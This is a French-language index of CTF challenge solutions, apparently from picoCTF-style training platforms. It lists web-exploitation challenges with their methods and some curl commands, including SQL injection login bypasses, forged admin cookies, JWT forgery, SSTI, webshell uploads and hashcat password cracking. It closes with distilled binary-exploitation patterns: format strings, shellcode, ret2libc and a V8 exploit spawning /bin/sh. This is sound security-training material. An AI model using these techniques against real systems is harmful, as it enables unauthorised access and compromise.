- Énoncé : > We have recovered a [binary](https://challenge-files.cylabacademy.net/library/4de47cc73b1c6e4976e058249b7181cfe15c64e28b5a4a0a54edefdf6608f118/rev) and a [text file](https://challenge-files.cylabacademy.net/library/4de47cc73b1c6e4976e058249b7181cfe15c64e28b5a4a0a54edefdf6608f118/rev_this). Can you

## OTP Implementation — reverse-engineering #92
- Méthode : inversion de jumble + XOR
- Énoncé : > Yay reversing! > > Relevant files: [otp](https://challenge-files.cylabacademy.net/library/ec233a396b9e59c9ae36797c2dc90a309c6e2166903052753d1c87d2f7449b56/otp) [enc_flag.txt](https://challenge-files.cylabacademy.net/library/ec233a396b9e59c9ae36797c2dc90a309c6e2166903052753d1c87d2f7449b56/enc_flag.
  - `Méthode : **inversion de jumble + XOR**.`

## Startup Company — web-exploitation #108
- Méthode : injection SQLite dans le champ moneys (concaténation + commentaire)
- Énoncé : > http://chatelaine.cylabacademy.net:<port>/
  - `Méthode : **injection SQLite dans le champ moneys (concaténation + commentaire)**.`

## It is my Birthday — web-exploitation #109
- Méthode : fichier cache /flag.txt
- Énoncé : > I sent out 2 invitations to all of my friends for my birthday! I'll know if they get stolen because the two invites look similar, and they even have the same md5 hash, but they are slightly different! You wouldn't believe how long it took me to find a collision. Anyway, see if you're invited by su

## More Cookies — web-exploitation #124
- Méthode : bit-flipping AES-CBC sur le cookie
- Énoncé : > I forgot Cookies can Be modified Client-side, so now I decided to encrypt them!
  - `Méthode : **bit-flipping AES-CBC sur le cookie**.`

## Web Gauntlet 3 — web-exploitation #128
- Méthode : bypass SQLi 25 caractères
- Énoncé : > Last time, I promise! Only 25 characters this time.
  - `Méthode : **bypass SQLi 25 caractères**.`

## Some Assembly Required 2 — web-exploitation #131
- Méthode : WASM + XOR 8
  - `Méthode : **WASM + XOR 8**.`

## GET aHEAD — web-exploitation #132
- Énoncé : > Find the flag being held on this server to get ahead of the competition

## Some Assembly Required 1 — web-exploitation #152
- Méthode : strings sur le WASM
  - `Méthode : **strings sur le WASM**.`
  - ``strings` est souvent suffisant : le flag est en clair dans le binaire.`

## Some Assembly Required 3 — web-exploitation #153
- Méthode : instanciation Node du wasm, comparaison de la zone transformee 0x430 avec l'attendu 0x400
- Énoncé : > wasm qCCYI0ajpD (942 octets) + JS obfusque

## Scavenger Hunt — web-exploitation #161
- Énoncé : > There is some interesting information hidden around this site. Can you find it?

## Cookies — web-exploitation #173
- Énoncé : > Who doesn't love cookies? Try to figure out the best one.
  - `Boucle sur le cookie `name=0..29` : à `name=18` la page change et affiche le flag.`
  - `Un cookie qui pilote l'état se teste par itération bornée.`

## Web Gauntlet 2 — web-exploitation #174
- Méthode : bypass SQLi sans or/and/=
- Énoncé : > This website looks familiar...
  - `Méthode : **bypass SQLi sans or/and/=**.`

## Most Cookies — web-exploitation #177
- Méthode : brute force de la clé Flask
- Énoncé : > Alright, enough of using my own encryption. Flask session cookies should be plenty secure! [server.py](https://challenge-files.cylabacademy.net/library/c424f4d4e7dce22f005f91fbdde5810705f89174622720a89563603e569df59d/server.py)

## 18 — Insp3ct0r — web-exploitation #18
- Énoncé : Un site statique est mis à disposition, et l'indice annonce explicitement trois parties (« There's 3 parts »). La question est de savoir comment inspecter le code d'une page web et où sont cachés les morceaux du flag.
  - `curl -s http://<hote>:<port>/ | head -60`
  - `curl -s http://<hote>:<port>/ | grep -i "flag"`
  - `curl -s http://<hote>:<port>/mycss.css | tail -5`
  - `curl -s http://<hote>:<port>/myjs.js | tail -5`
  - `curl -s http://<hote>:<port>/$f`
  - `commentaire n'est pas un effacement : c'est du texte dans la réponse HTTP, et curl le récupère aussi`

## Super Serial — web-exploitation #180
- Méthode : PHP object injection via cookie deserialise + lecture de fichier
- Énoncé : > http://xebec.cylabacademy.net:<port>/
  - `Méthode : **PHP object injection via cookie deserialise + lecture de fichier**.`

## Some Assembly Required 4 — web-exploitation #182
- Méthode : wasm2wat + inversion transform XOR par position + permutation de paires
- Énoncé : > wasm ZoRd23o0wd + rqe4VVml5W.js (obfusque)
  - `Méthode : **wasm2wat + inversion transform XOR par position + permutation de paires**.`

## X marks the spot — web-exploitation #185
- Méthode : injection XPath aveugle via contains()
- Énoncé : > http://xebec.cylabacademy.net:<port>/
  - `Méthode : **injection XPath aveugle via contains()**.`

## Bithug — web-exploitation #190
- Méthode : SSRF via webhooks + injection de template, puis packfile git pour devenir collaborateur du depot cache
- Technique : SSRF via webhooks + injection de template, puis packfile git pour devenir collaborateur du depot cache.
- Énoncé : > fichier du challenge
  - `Méthode : **SSRF via webhooks + injection de template, puis packfile git pour devenir collaborateur du depot cache**.`

## login — web-exploitation #200
- Méthode : flag dans le JS en base64
- Énoncé : > My dog-sitter's brother made this website but I can't get in; can you help? > [login.mars.cylabacademy.net](https://login.mars.cylabacademy.net)
  - `Méthode : **flag dans le JS en base64**.`

## caas — web-exploitation #202
- Méthode : injection de commande via $()
- Énoncé : > Now presenting [cowsay as a service](https://caas.mars.cylabacademy.net)
  - `Méthode : **injection de commande via $()**.`

## notepad — web-exploitation #204
- Méthode : path traversal backslash + SSTI sans underscore
- Énoncé : > https://notepad.mars.cylabacademy.net
  - `Méthode : **path traversal backslash + SSTI sans underscore**.`

## JAuth — web-exploitation #236
- Méthode : JWT alg=none : signature vide acceptee
- Énoncé : > http://xebec.cylabacademy.net:<port>/
  - `Méthode : **JWT alg=none : signature vide acceptee**.`

## JaWT Scratchpad — web-exploitation #25
- Méthode : crack JWT + forge admin
- Énoncé : > Check the admin scratchpad!
  - `Méthode : **crack JWT + forge admin**.`
  - `JWT HS256 signe avec un secret faible, casse par brute force multiprocessus sur `rockyou.txt` : `ilovepico`. On forge `{"user": "admin"}` et la page affiche le flag.`

## Forbidden Paths — web-exploitation #270
- Méthode : path traversal
- Énoncé : > Can you get the flag? > > We know that the website files live in `/var/www/html/` and the flag is at `/flag.txt` > but the website is filtering absolute file paths. Can you get past the filter > to read the flag?
  - `Méthode : **path traversal**.`

## Includes — web-exploitation #274
- Énoncé : > Can you get the flag?

## Inspect HTML — web-exploitation #275
- Énoncé : > Can you get the flag?
  - `« Inspect » = `Ctrl+U` / `curl`, pas le rendu. Les commentaires HTML sont une cachette classique.`

## 277 — Live Art — Web Exploitation — web-exploitation #277
- Énoncé : > There's nothing quite as fun as drawing for an audience. So sign up for LiveArt > today and show the world what you can do.
  - `La page `/drawing/:page` construit un `<img>` en passant les paramètres du **hash** à React via`
  - ``{...params}`. React 17 refuse normalement les attributs `on*` (protection contre ce type d'injection`
  - `Payload envoyé au bot via `POST /fan-mail {"url": ...}` :`

## Local Authority — web-exploitation #278
- Énoncé : > Can you get the flag?
  - ``secure.js` donne `admin:strongPassword098765`; `login.php` pose en JS le hash `2196812e91c29df34f5e217cfd639881` dans un formulaire caché vers `admin.php`.`

## 288 — Power Cookie — web-exploitation #288
- Énoncé : « Pouvez-vous obtenir le flag ? Rendez-vous sur ce site et voyez ce que vous pouvez découvrir. » Une instance web est fournie (`saturn.picoctf.net:<port>`), avec une page d'accueil proposant un bouton du type « Continue as guest ».
  - `Le titre est l'indice complet : le contrôle d'accès est porté par un **cookie côté client**, donc entièrement sous contrôle de l'utilisateur.`
  - `1. La page d'accueil ne pose aucun cookie tant qu'on n'a pas cliqué.`
  - `2. Le clic sur « Continue as guest » déclenche une réponse contenant `Set-Cookie: isAdmin=0`.`
  - `curl -i saturn.picoctf.net:PORT/`
  - `curl -i -b "isAdmin=1" saturn.picoctf.net:PORT/`
  - `On voit d'abord la réponse sans cookie, puis la même requête avec la valeur forcée : la page administrateur contient le flag.`
  - `curl -i -c jar.txt saturn.picoctf.net:PORT/guest`
  - `curl -i -b jar.txt saturn.picoctf.net:PORT/`
  - `Le jar récupère le `Set-Cookie` initial ; on l'édite (`isAdmin=1`) ou on force l'en-tête à la main :`
  - `curl -i -H "Cookie: isAdmin=1" saturn.picoctf.net:PORT/`

## Java Script Kiddie — web-exploitation #29
- Méthode : reconstruction PNG + QR
- Énoncé : > The image link appears broken...

## Roboto Sans — web-exploitation #291
- Méthode : robots.txt + base64
- Énoncé : > The flag is somewhere on this web application not necessarily on the website. Find it.
  - `Méthode : **robots.txt + base64**.`
  - ``robots.txt` liste des chemins, dont certains **en base64** : `anMvbXlmaWxlLnR4dA==` = `js/myfile.txt`. Decoder les entrées du robots avant de conclure.`

## Search source — web-exploitation #295
- Méthode : lecture des fichiers source
- Énoncé : > The developer of this website mistakenly left an important artifact in the website source, can you find it?

## Secrets — web-exploitation #296
- Méthode : enumeration de repertoires
- Énoncé : > We have several pages hidden. Can you find the one with the flag?

## SQL Direct — web-exploitation #303
- Méthode : psql direct
- Énoncé : > Connect to this PostgreSQL server and find the flag!

## SQLiLite — web-exploitation #304
- Méthode : SQL injection classique
- Énoncé : > Can you login to this website?
  - `Méthode : **SQL injection classique**.`

## Java Script Kiddie 2 — web-exploitation #33
- Méthode : reconstruction PNG + QR
- Énoncé : > The image link appears broken... twice as badly...

## findme — web-exploitation #349
- Méthode : chaîne de redirections + base64
- Énoncé : > Help us test the form by submiting the username as `test` and password as `test!`
  - `Méthode : **chaîne de redirections + base64**.`

## Java Code Analysis!?! — web-exploitation #355
- Méthode : secret JWT '1234' + role Admin
- Énoncé : > BookShelf Pico, my premium online book-reading service. > > I believe that my website is super secure. I challenge you to prove me wrong by reading the 'Flag' book!
  - `Méthode : **secret JWT '1234' + role Admin**.`

## MatchTheRegex — web-exploitation #356
- Méthode : regex + endpoint /flag
- Énoncé : > How about trying to match a regular expression
  - `Méthode : **regex + endpoint /flag**.`
  - `La page contient un JS avec un regex en commentaire : `^a.....y!?`. L'endpoint `/flag?input=` renvoie le flag si l'entrée matche. `a` + 5 caractères + `y` suffit.`

## More SQLi — web-exploitation #358
- Méthode : SQL injection UNION-based (SQLite) : bypass login puis extraction
- Énoncé : > http://chatelaine.cylabacademy.net:<port>/
  - `Méthode : **SQL injection UNION-based (SQLite) : bypass login puis extraction**.`

## msfroggenerator2 — web-exploitation #360
- Méthode : traefik semicolon injection
- Énoncé : > The FSF made a customizable msfrog generator, fully client side using canvas magic.
  - `Méthode : **traefik semicolon injection**.`
  - `?url=http://openresty:8080/?id=x;url=javascript:<payload>`

## SOAP — web-exploitation #376
- Méthode : XXE dans le formulaire /data
- Énoncé : > The web project was rushed and no security assessment was done. Can you read the /etc/passwd file?
  - `Méthode : **XXE dans le formulaire /data**.`

## where are the robots — web-exploitation #4
- Énoncé : > Can you find the robots?

## 406 — Bookmarklet — web-exploitation #406
- Énoncé : L'énoncé demande pourquoi chercher le flag alors qu'un bookmarklet peut l'afficher, et invite à naviguer sur la page pour le trouver.
  - `Réimplémenter la boucle dans n'importe quel interpréteur JavaScript, ou en Python :`

## IntroToBurp — web-exploitation #419
- Méthode : bypass 2FA par suppression du parametre
- Énoncé : > This website puts a two-factor prompt between you and the flag. Register an > account, then take a close look at the requests your browser is actually > sending.
  - `Méthode : **bypass 2FA par suppression du parametre**.`

## Unminify — web-exploitation #426
- Méthode : lecture du code source
- Énoncé : > I don't like scrolling down to read the code of my website, so I've squished it. As a bonus, my pages load faster!

## WebDecode — web-exploitation #427
- Énoncé : > Do you know how to use the web inspector?
  - ``/about.html` contient une chaîne base64 dans un commentaire ; décodée elle donne le flag.`
  - `Lire le HTML brut, puis décoder tout ce qui ressemble à du base64.`

## No Sql Injection — web-exploitation #443
- Méthode : operateurs MongoDB dans le login
- Énoncé : > Can you try to get access to this website to get the flag? > > You can download the source [here](https://challenge-files.cylabacademy.net/library/e816616cce018bb909bf10b0a5771f5a6995338ad05cdb94f0a34692d83ac3b9/app.tar.gz).

## Trickster — web-exploitation #445
- Méthode : double extension + magic bytes
- Énoncé : > I found a web app that can help process images: PNG images only!

## elements — web-exploitation #447
- Méthode : chaîne d'elements -> XSS via /remoteCraft + bypass CSP (chrome.experimental.
- Énoncé : > elements.tar.gz (clone infinite craft + CSP stricte)
  - `Méthode : **chaîne d'elements -> XSS via /remoteCraft + bypass CSP (chrome.experimental.*)**.`

## logon — web-exploitation #46
- Énoncé : > The factory is hiding things from all of its users.
  - `Application Flask : `Cookie: admin=True` sur `/flag` suffit — le contrôle d'accès repose sur un cookie non signé.`
  - `Un cookie de rôle non signé est une porte ouverte.`

## Apriti sesamo — web-exploitation #467
- Méthode : PHP type juggling : tableaux passes a sha1() -> null === null
- Énoncé : > http://chatelaine.cylabacademy.net:<port>/impossibleLogin.php

## Cookie Monster Secret Recipe — web-exploitation #469
- Méthode : cookie base64 URL-encode
- Énoncé : > Cookie Monster has hidden his top-secret cookie recipe somewhere on his website. As an aspiring cookie detective, your mission is to uncover this delectable secret. Can you outsmart Cookie Monster and find the hidden recipe?
  - `Méthode : **cookie base64 URL-encode**.`

## head-dump — web-exploitation #476
- Méthode : endpoint /heapdump expose
- Énoncé : > Welcome to the challenge! In this challenge, you will explore a web application and find an endpoint that exposes a file containing a hidden flag. > > The application is a simple blog website where you can read articles about various topics, including an article about API Documentation. Your goal 

## Pachinko Revisited — web-exploitation #478
- Énoncé : > Find all artifacts and instance connections in **Pachinko**. Submit flag two here.
  - `pas les triples de portes (le compilateur replie `!(x & x)` en simple `xor -1`).`
  - `0x0000 load_imm r0, 0x6f73 0x0008 load_imm r2, 0x2e69`
  - `$ python _z_solve478.py`
  - `$ python _z_submit.py "478=<REDACTED>"`

## WebSockFish — web-exploitation #480
- Méthode : WebSocket non authentifie (score d'échecs)
- Énoncé : > Can you win in a convincing manner against this chess bot? He won't go easy on you!

## n0s4n1ty 1 — web-exploitation #482
- Méthode : upload de webshell PHP + sudo NOPASSWD
- Énoncé : > A developer has added profile picture upload functionality to a website. > However, the implementation is flawed, and it presents an opportunity for you. > Your mission, should you choose to accept it, is to navigate to the provided > web page and locate the file upload area. Your ultimate goal is
  - `> A developer has added profile picture upload functionality to a website.`
  - `> web page and locate the file upload area. Your ultimate goal is to find the`
  - `Méthode : **upload de webshell PHP + sudo NOPASSWD**.`

## 3v@l — web-exploitation #484
- Méthode : bypass de blocklist sur eval
- Énoncé : > ABC Bank's website has a loan calculator to help its clients calculate the amount they pay if they take a loan from the bank. Unfortunately, they are using an `eval` function to calculate the loan. Bypassing this will give you Remote Code Execution (RCE). Can you exploit the bank's calculator and 
  - `Méthode : **bypass de blocklist sur eval**.`

## SSTI2 — web-exploitation #488
- Méthode : SSTI Jinja2 + bypass de filtre par \x5f
- Énoncé : > I made a cool website where you can announce whatever you want! I read about input sanitization, so now I remove any kind of characters that could be a problem :)
  - `Méthode : **SSTI Jinja2 + bypass de filtre par \x5f**.`

## SSTI1 — web-exploitation #492
- Méthode : SSTI Jinja2 -> RCE
- Énoncé : > I made a cool website where you can announce whatever you want! Try it out!
  - `Méthode : **SSTI Jinja2 -> RCE**.`

## Pachinko — web-exploitation #494
- Méthode : circuit NAND : IDs de noeuds 1-4 entrées, 5-8 sorties ; NOT = NAND(x,x)
- Énoncé : > server.tar.gz (Express + WASM Verilog)

## 496 — secure-email-service (Web / S/MIME) — web-exploitation #496
- Énoncé : > S/MIME means secure email, right?
  - `Instance : `python _z_start2.py 496` → `http://<host>:<port>/` ; `GET /api/password` donne le`
  - `const signed = await getSigned(msg.data, await rootCert()); // openssl.wasm cms -verify`
  - `Le payload du Subject d'un mail envoyé à `admin@ses` est donc recopié par `reply.html``
  - `+ z3, 2 twists, ~7 s) prédit la suite. **Un envoi signé consomme DEUX valeurs** : d'abord`
  - `4. **Injection de partie** : dans le corps signé, `\n--B1␠` suivi de`
  - ``Content-Type : text/html` + `Content-Transfer-Encoding : base64` + b64 crée une partie`
  - `empêche `_make_boundary` de renommer la boundary (regex `^--B(--)?$`).`
  - `* `openssl.wasm` résout les en-têtes dupliqués de façon **ni premier ni dernier** : avec`
  - ``Content-Type` visibles par OpenSSL doivent être le vrai `multipart/signed`.`
  - `* Le générateur Python (3.12 **et** 3.14, mesuré sur le serveur via un envoi à soi-même)`

## byp4ss3d — web-exploitation #518
- Méthode : upload .htaccess + shell PNG
- Énoncé : > A university's online registration portal asks students to upload their ID cards for verification. The developer put some filters in place to ensure only image files are uploaded but are they enough? Take a look at how the upload is implemented. Maybe there's a way to slip past the checks and inte
  - `Méthode : **upload .htaccess + shell PNG**.`

## Crack the Gate 1 — web-exploitation #520
- Méthode : commentaire HTML ROT13 -> en-tete X-Dev-Access: yes
- Énoncé : > http://chatelaine.cylabacademy.net:<port>/

## Crack the Gate 2 — web-exploitation #521
- Méthode : rate-limit bypass via X-Forwarded-For
- Énoncé : > The login system has been upgraded with a basic rate-limiting mechanism that locks out repeated failed attempts from the same source. We’ve received a tip that the system might still trust user-controlled headers. Your objective is to bypass the rate-limiting restriction and log in using the known
  - `Méthode : **rate-limit bypass via X-Forwarded-For**.`

## 59 — Irish-Name-Repo 2 — web-exploitation #59
- Énoncé : Un site propose un formulaire de connexion administrateur (`login.php`). L'énoncé indique qu'un attaquant a déjà contourné l'authentification et que le service a été « renforcé » depuis (« Someone has bypassed the login before, and now it's being strengthened »). L'objectif reste de se connecter san
  - `curl -s http://<hote>:<port>/login.php | grep -E 'form|input'`
  - `curl -s http://<hote>:<port>/login.php --data "username=admin&<REDACTED>`
  - `3. Déplacer l'injection sur le nom d'utilisateur :`
  - `curl -s http://<hote>:<port>/login.php --data "username=admin'--&password=1"`
  - `curl -s http://<hote>:<port>/login.php \`
  - `- **Encodage du `+` et des quotes.** En `--data`, curl envoie le corps tel quel : `+` est une espace`

## 66 — dont-use-client-side — web-exploitation #66
- Énoncé : Un « portail de connexion sécurisé » demande un mot de passe validé côté navigateur. Aucun compte n'est fourni et le service ne semble pas disposer de backend : l'indice est « Never trust the client ».
  - `curl -s http://<hote>:<port>/ | sed -n '/<script/,/<\/script>/p'`
  - `curl -s http://<hote>:<port>/ | grep -o 'src="[^"]*"'`
  - `curl -s http://<hote>:<port>/md5.js | head -5`
  - `curl -s http://<hote>:<port>/ | grep substring | sed "s/') {/\n/g" \`
  - `- **`md5.js`.** Le fichier est chargé mais jamais utilisé : chercher un hash à casser est une fausse`

## Client-side-again — web-exploitation #69
- Méthode : deobfuscation JS + substring
- Énoncé : > Can you break into this super secure portal?

## North-South — web-exploitation #725
- Méthode : geo-routing nginx contourne par un exit Tor islandais
- Énoncé : > http://chatelaine.cylabacademy.net:<port>/

## Sql Map1 — web-exploitation #729
- Méthode : SQLi UNION sur SQLite pour dumper les MD5, puis cassage rockyou -> login legitime
- Énoncé : > http://xebec.cylabacademy.net:<port>/login.php

## 739 — Old Sessions — web-exploitation #739
- Énoncé : « Proper session timeout controls are critical for securing user accounts. If a user logs in on a public computer but doesn't log out, and session expiration dates are misconfigured, the session may remain active indefinitely, allowing an attacker to access the account without ever knowing the passw
  - `L'application est écrite en **Flask** et authentifie uniquement via un **cookie de session**.`
  - `l'utilisateur en cherchant l'identifiant contenu dans le cookie dans sa table de sessions. Qui`
  - `possède le cookie est l'utilisateur — c'est le principe même d'une session, et c'est aussi sa`
  - `actifs** en base, avec, pour chacun, le contenu du payload — dont le propriétaire, sous la forme`
  - `Trois informations par ligne : l'identifiant de session (celui qui va dans le cookie), la valeur`
  - `curl -c jar.txt -d 'username=test&<REDACTED> http://<HOST>:<PORT>/register`
  - `curl -c jar.txt -b jar.txt -d 'username=test&<REDACTED> http://<HOST>:<PORT>/login`
  - `Le cookie jar `jar.txt` conserve la session de notre compte. Il n'est pas nécessaire pour l'exploit`
  - `et à observer le format du cookie.`
  - `curl -s -b jar.txt http://<HOST>:<PORT>/sessions | grep -i admin`

## 743 — Fool the Lockout — web-exploitation #743
- Énoncé : > Your friend is building a simple website with a login page. To stop brute forcing and credential stuffing, they've added an IP-based rate limit. Can you bypass the rate limit, log in, and capture the flag?
  - `curl -s http://<HOST>:<PORT>/ | head -50`
  - `curl -s http://<HOST>:<PORT>/static/app.js | grep -iE 'limit|attempt|window'`
  - `python3 solve.py | tee run.log`

## 747 — Secret Box — web-exploitation #747
- Énoncé : > This secret box is designed to conceal your secrets. It's perfectly secure - only you can see what's inside. Or can you? Try uncovering the admin's secret.
  - `C'est une injection SQL de **second ordre** au sens où la donnée voyage : ce que l'on saisit n'est pas exécuté à la connexion, mais au moment de l'`INSERT`. La base est SQLite.`
  - `curl -s http://<HOST>:<PORT>/ -o index.html`
  - `curl -s http://<HOST>:<PORT>/source -o src.zip`
  - `curl -s -c jar.txt -d 'username=test&<REDACTED> http://<HOST>:<PORT>/register`
  - `curl -s -c jar.txt -b jar.txt -d 'username=test&<REDACTED> http://<HOST>:<PORT>/login`
  - `Payload envoyé comme contenu du secret :`
  - `curl -s -b jar.txt \`
  - `curl -s -b jar.txt http://<HOST>:<PORT>/secrets`
  - `curl -s -c admin.txt --data-urlencode "username=admin" \`
  - `curl -s -b admin.txt http://<HOST>:<PORT>/secrets`

## 749 — Credential Stuffing — web-exploitation #749
- Énoncé : > Credential stuffing is the automated injection of stolen username and password pairs into website login forms, in order to fraudulently gain access to user accounts. Download the credentials dump `creds-dump.txt`.
  - `nc <HOST> <PORT>`
  - `Le `nc` manuel montre le dialogue exact : deux prompts, puis une réponse du type `Welcome back` ou `Invalid credentials`. C'est ce message qu'il faudra rechercher dans le script.`
  - `python3 stuff.py | tee result.log`

## 750 — Hashgate — web-exploitation #750
- Énoncé : > You have gotten access to an organisation's portal. Submit your email and password, and it redirects you to your profile. But be careful: just because access to the admin isn't directly exposed doesn't mean it's secure. Can you find your way into the admin's profile and capture the flag?
  - `python3 -c "import hashlib; print(hashlib.md5(b'3000').hexdigest())"`
  - `L'identifiant du compte invité est donc `3000`, et le hash n'est qu'un habillage du numéro.`
  - `curl -s http://<HOST>:<PORT>/login | grep -iE 'guest|hardcod'`
  - `curl -s -c jar.txt -d 'email=guest@picoctf.org&<REDACTED> \`
  - `ADMIN=$(python3 -c "import hashlib;print(hashlib.md5(b'3012').hexdigest())")`
  - `curl -s -b jar.txt "http://<HOST>:<PORT>/profile/$ADMIN"`
  - `- **Le saut de ligne dans le hash.** `md5(b"3000\n")` n'a rien à voir avec `md5(b"3000")` ; en shell, `echo` ajoute `\n`, donc on utilise `printf` ou `hashlib` dans un script.`

## ORDER ORDER — web-exploitation #752
- Méthode : second-order sqli
- Énoncé : > Can you try to get the flag from our website? I've prepared my queries everywhere! I think!
  - ``username` ou `page` ne produit aucune erreur SQL. Le seul point d'injection est **differe** :`
  - `sa requête. C'est une **injection de second ordre** — la charge est stockee proprement, puis`
  - `(`aDNyM19uMF9mMTRn` = base64 de `h3r3_n0_f14g`.)`
  - `- Un formulaire qui « accepte les quotes sans broncher » ne prouve pas l'absence d'injection :`

## 765 — No FA — web-exploitation #765
- Énoncé : > Seems like some data has been leaked! Can you get the flag?
  - `Or un cookie de session Flask est **signé, pas chiffré**. Sa forme est`
  - ``base64url(payload).timestamp.hmac_sha1` : la signature (HMAC avec `SECRET_KEY`) empêche de`
  - `modifier le payload, mais elle n'empêche pas de le **lire**. Un simple décodage base64 du premier`
  - `2. Isoler l'empreinte de l'admin et la casser hors ligne. `hashcat` en mode 1400 traite le`
  - `echo '<hash_admin>' > hash.txt`
  - `hashcat -m 1400 -a 0 hash.txt /usr/share/wordlists/rockyou.txt`
  - `hashcat -m 1400 hash.txt --show`
  - `redirige vers la page de vérification. C'est à cette étape que le cookie utile est émis : il faut`
  - `4. Décoder le premier segment du cookie `session` :`
  - `import base64, json`

## Irish-Name-Repo 3 — web-exploitation #8
- Méthode : SQLi + ROT13
- Énoncé : > Try to see if you can login as admin!

## Irish-Name-Repo 1 — web-exploitation #80
- Méthode : SQLi + debug=1
- Énoncé : > Do you think you can log us in? Try to see if you can login!

## Web Gauntlet — web-exploitation #88
- Méthode : bypass de filtres SQLi sur 5 rounds
- Énoncé : > Can you beat the filters?
  - `Méthode : **bypass de filtres SQLi sur 5 rounds**.`

## picobrowser — web-exploitation #9
- Méthode : User-Agent + lien /flag
- Énoncé : > This website can be rendered only by **picobrowser**, go and catch the flag!


## Patterns distillés (537 puces)

Signaux → techniques, sans flag ni secret.

- **Fiction IA — permissions** : l'énoncé oppose l'assistant qui conseille à l'agent qui agit → parcourir l'intrigue en validant à chaque étape la permission, le garde-fou et le checkpoint de revue avant toute action autonome.
- **Perceptron 1D — sondage** : le service répond « fire » ou non pour chaque entier envoyé → envoyer une plage d'entiers, repérer les deux valeurs qui encadrent le basculement, en déduire w et b puis soumettre avec `TEST`.
- **Perceptron 2D — bornes affichées** : la connexion annonce les bornes puis renvoie un booléen par paire (x,y) → fixer y, balayer x, recommencer pour plusieurs y, reconstruire w1*x+w2*y+b=0 puis envoyer les trois entiers via `TEST`.
- **Perceptron 1D — bissection** : le seuil est inconnu mais la sortie est binaire → bissecter le plus petit entier qui fait fire, puis aligner les huit dernières sorties sur la séquence `01110000`.
- **Perceptron 2D — bissection par ligne** : bornes fournies à la connexion et réponse binaire par paire → balayer y et bissecter x à chaque y pour tracer la frontière, puis caler les huit derniers bits sur `01110000`.
- **Perceptron 1D — séparateur simple** : tous les points positifs commencent à x=1 → poser w=1, b=-1 (condition x>=1) et soumettre dès que le tracé classe correctement chaque point.
- **Perceptron 2D — réglage manuel** : le tracé ASCII se rafraîchit à chaque modification → ajuster w1 puis w2 pour orienter la droite, ensuite b pour la translater jusqu'à séparer tous les points étiquetés.
- **Perceptron 2D — séparateur horizontal** : la dimension x seule rend les points inséparables mais l'ajout de y les rend séparables → poser w1=0, w2>0 et b juste sous zéro (condition y>0), vérifier sur le tracé.
- **Perceptron 3D — parité** : le frontend affiche les mises à jour de la règle classique sur la parité 3 bits → fixer un learning rate à 0.2, déclencher l'entraînement et laisser la frontière 3D converger.
- **Perceptron — recherche de taux** : le jeu de données est volontairement doux et plusieurs taux convergent → balayer les learning rates et soumettre le premier qui atteint 100 % de précision.
- **Perceptron — cinq taux (variante 0.3)** : l'énoncé exige cinq taux distincts à 100 % → tester 0.3 puis ses voisins, valider chaque réussite avant de passer au taux suivant.
- **Perceptron — cinq taux (variante 0.26)** : même contrainte de cinq réussites → partir de 0.26 et affiner autour de cette valeur pour accumuler les cinq taux acceptés.
- **Perceptron — trou central** : un point négatif est entouré de points positifs → utiliser un learning rate de 0.2 et s'arrêter dès que la frontière encercle le point central.
- **Perceptron — XNOR** : la précision plafonne à 75 % car XNOR n'est pas linéairement séparable → régler le learning rate à 0.02 et viser le seuil annoncé de 75 %, pas 100 %.
- **Perceptron — XOR** : même plafond à 75 % sur des données XOR → learning rate 0.02, arrêt dès que le seuil de précision demandé est atteint.
- **Fiction IA — vérification** : des affirmations, codes et citations sont presque-corrects → recalculer et contre-vérifier chaque élément avant de continuer l'intrigue au lieu de faire confiance à la réponse assurée.
- **Format string — clé d'API** : l'option 1 collecte une clé passée directement à `printf` → envoyer `%x.` répétés, lire les mots de la pile et reconstruire la chaîne secrète octet par octet.
- **Gauntlet 1 — pile exécutable** : le binaire fuit une adresse de pile via `printf("%p")` et la pile est exécutable → récupérer cette adresse, placer le shellcode au décalage connu et rediriger le retour dessus.
- **Gauntlet 3 — one_gadget** : une chaîne ROP est impossible car `strcpy` coupe aux octets nuls → obtenir la base libc par format string, calculer l'adresse d'un one_gadget et sauter directement dessus.
- **V8 — wasm RWX** : le patch du moteur rend la mémoire wasm lisible/écrivable/exécutable → reprendre l'exploit exd0tpy tel quel sans `--allow-natives-syntax` et exécuter `execve("/bin/sh", ["-c", "cat <fichier du flag>"])`.
- **V8 — génération et livraison** : l'artefact `source.tar.gz` contient le patch et `_z_v8_kit_build.py` → générer le JS depuis le shellcode puis `p.sendlineafter(b'5k:', str(len(exploit)).encode())` et `p.sendlineafter(b'please!!\n', exploit)`.
- **V8 — instances éphémères** : les ports d'instance expirent vite et `d8` pèse 150-200 Mo à faible débit → relancer `_z_start2.py <id>` juste avant la connexion et envoyer l'exploit directement sans télécharger le binaire.
- **V8 — patch Turboflan** : le service exécute le JS soumis dans `d8` et renvoie la sortie → lire `turboflan.diff`, construire le script qui active la primitive introduite et extraire la cible depuis la sortie standard.
- **Injection Python 2** : le programme appelle `input()` sur les réponses → fournir une expression Python évaluée (par exemple une lecture de fichier) au lieu d'une valeur littérale.
- **Gauntlet 2 — pile RWE** : aucune adresse n'est fournie par `%p` → utiliser le format string pour lire une adresse de pile dans les arguments, puis y déposer le shellcode et détourner le retour.
- **Heapedit — gdb au lancement** : `ptrace_scope=1` interdit l'attach à un processus existant → faire lancer le binaire par gdb avec `gdb -q -batch -nx -x w29.gdb ./hedit29 < in.txt` et `break *0x400a43` sur glibc 2.29.
- **Stonk Market — écriture large** : `printf(user_buf)` est la seule faille et un `%hhn` sur une adresse pile tronquée provoque SIGSEGV en gdb → employer `%ln` pour écrire les huit octets d'un pointeur et viser le RCE.
- **Stonk Market — payload séquentiel** : les arguments positionnels ne sont pas utilisables → enchaîner les écritures dans l'ordre de la pile et garder le payload strictement séquentiel.
- **Stonk Market — shell interactif** : le shell démarre mais ne lit rien si la commande est pipée, à cause du `scanf` qui consomme le buffer stdio → envoyer la commande en mode interactif après l'invite ; prévoir un timeout car le flux sortant est lent et l'instance meurt vers 250-500 s.
- **Gauntlet 0 — handler SIGSEGV** : un simple débordement suffit à faire tomber le programme → provoquer le SIGSEGV pour déclencher le handler qui affiche la réponse, sans wrapper autour du résultat.
- **The Office — malloc maison** : le menu propose ajout, suppression, liste et récupération de jeton, avec un allocateur custom à canaris → analyser la structure de chaque chunk et viser le champ téléphone rempli par `scanf("%s")`, non borné.
- **The Office — PTY** : le service passe par un pseudo-terminal en mode canonique avec écho et coupe le payload envoyé d'un bloc → fractionner l'envoi en attendant chaque invite, sinon tester puis relancer une connexion propre.
- **Here's a LIBC — ret2libc** : l'énoncé fournit la libc → faire fuiter l'adresse de `puts` via le format string/ROP, calculer la base libc puis appeler `system("/bin/sh")` dans un second flow.
